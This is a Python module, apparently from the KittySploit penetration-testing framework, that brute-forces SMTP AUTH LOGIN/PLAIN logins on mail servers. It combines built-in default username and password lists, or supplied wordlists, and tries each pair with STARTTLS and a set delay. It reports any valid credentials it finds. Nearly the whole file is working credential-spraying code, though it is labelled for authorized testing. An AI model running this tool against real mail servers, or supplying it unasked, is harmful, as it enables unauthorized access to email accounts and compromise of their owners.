#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SMTP AUTH LOGIN / PLAIN credential spray (authorized targets only)."""

from __future__ import annotations

import itertools
import os
import time
from typing import Any, List, Tuple

from kittysploit import *
from lib.protocols.tcp.tcp_scanner_client import Tcp_scanner_client
from lib.scanner.smtp.client import SmtpScannerMixin

DEFAULT_SMTP_USERS = [
    "admin",
    "postmaster",
    "root",
    "info",
    "mail",
    "test",
    "user",
    "smtp",
]
DEFAULT_SMTP_PASSWORDS = [
    "",
    "password",
    "admin",
    "123456",
    "postmaster",
    "mail",
    "test",
    "smtp",
    "changeme",
]


class Module(Auxiliary, Tcp_scanner_client, SmtpScannerMixin):
    __info__ = {
        "name": "SMTP AUTH Login Spray",
        "description": (
            "Tests SMTP AUTH LOGIN/PLAIN credentials on ports 25/587/465. "
            "Uses STARTTLS when offered. Authorized testing only."
        ),
        "author": ["KittySploit Team"],
        "tags": ["auxiliary", "scanner", "tcp", "smtp", "credentials", "bruteforce"],
        "agent": {
            "risk": "intrusive",
            "effects": ["credential_spray", "network_probe"],
            "expected_requests": 30,
            "reversible": True,
            "approval_required": True,
            "produces": ["credentials", "risk_signals"],
            "chain": {
                "consumes_capabilities": ["service_identified", "smtp_auth_surface"],
                "produces_capabilities": [
                    {"capability": "smtp_access", "from_detail": "username"},
                    "credentials",
                ],
                "suggested_followups": [],
            },
        },
    }

    port = OptPort(587, "SMTP submission port", True)
    username = OptString("", "Single username", False)
    password = OptString("", "Single password", False)
    usernames_file = OptFile("", "Usernames file (one per line)", False)
    passwords_file = OptFile("", "Passwords file (one per line)", False)
    use_starttls = OptBool(True, "Use STARTTLS when advertised", False)
    delay = OptFloat(0.25, "Delay between attempts (seconds)", False)
    max_attempts = OptInteger(60, "Max credential pairs to try (0 = unlimited)", False)
    stop_on_success = OptBool(True, "Stop after first valid login", False)

    def _load_lines(self, path: str, fallback: List[str]) -> List[str]:
        if not path or not os.path.isfile(path):
            return list(fallback)
        lines: List[str] = []
        with open(path, "r", encoding="utf-8", errors="ignore") as fp:
            for raw in fp:
                line = raw.strip()
                if line and not line.startswith("#"):
                    lines.append(line)
        return lines or list(fallback)

    def _pairs(self) -> List[Tuple[str, str]]:
        single_user = str(self.username or "").strip()
        if single_user:
            return [(single_user, str(self.password or ""))]

        users = self._load_lines(str(self.usernames_file or ""), DEFAULT_SMTP_USERS)
        passwords = self._load_lines(str(self.passwords_file or ""), DEFAULT_SMTP_PASSWORDS)
        pairs = list(itertools.product(users, passwords))
        cap = int(self.max_attempts or 0)
        if cap > 0:
            pairs = pairs[:cap]
        return pairs

    def run(self):
        host = self._host()
        if not host:
            print_error("Target is required")
            return {"error": "missing_target"}

        port = int(self.port or 587)
        if not self.is_tcp_open(host=host, port=port):
            print_error(f"TCP {host}:{port} is closed")
            return {"error": "port_closed"}

        pairs = self._pairs()
        print_info(f"SMTP AUTH spray on {host}:{port} ({len(pairs)} pair(s))")
        findings: List[dict] = []

        for user, passwd in pairs:
            attempt = self.smtp_scanner(host=host, port=port, timeout=max(self._timeout(), 12.0)).try_auth_login(
                user,
                passwd,
                use_starttls=bool(self.use_starttls),
            )
            if attempt.get("success"):
                print_success(f"Valid SMTP credentials: {user}:{passwd!r}")
                findings.append({"username": user, "password": passwd})
                self.set_info(severity="high", username=user, password=passwd)
                if bool(self.stop_on_success):
                    break
            else:
                err = str(attempt.get("error") or "")
                if err and "not_smtp" in err:
                    print_error(err)
                    return {"error": err, "findings": findings}
            if float(self.delay or 0) > 0:
                time.sleep(float(self.delay))

        if not findings:
            print_info("No valid SMTP credentials found")
        return {"target": host, "port": port, "findings": findings}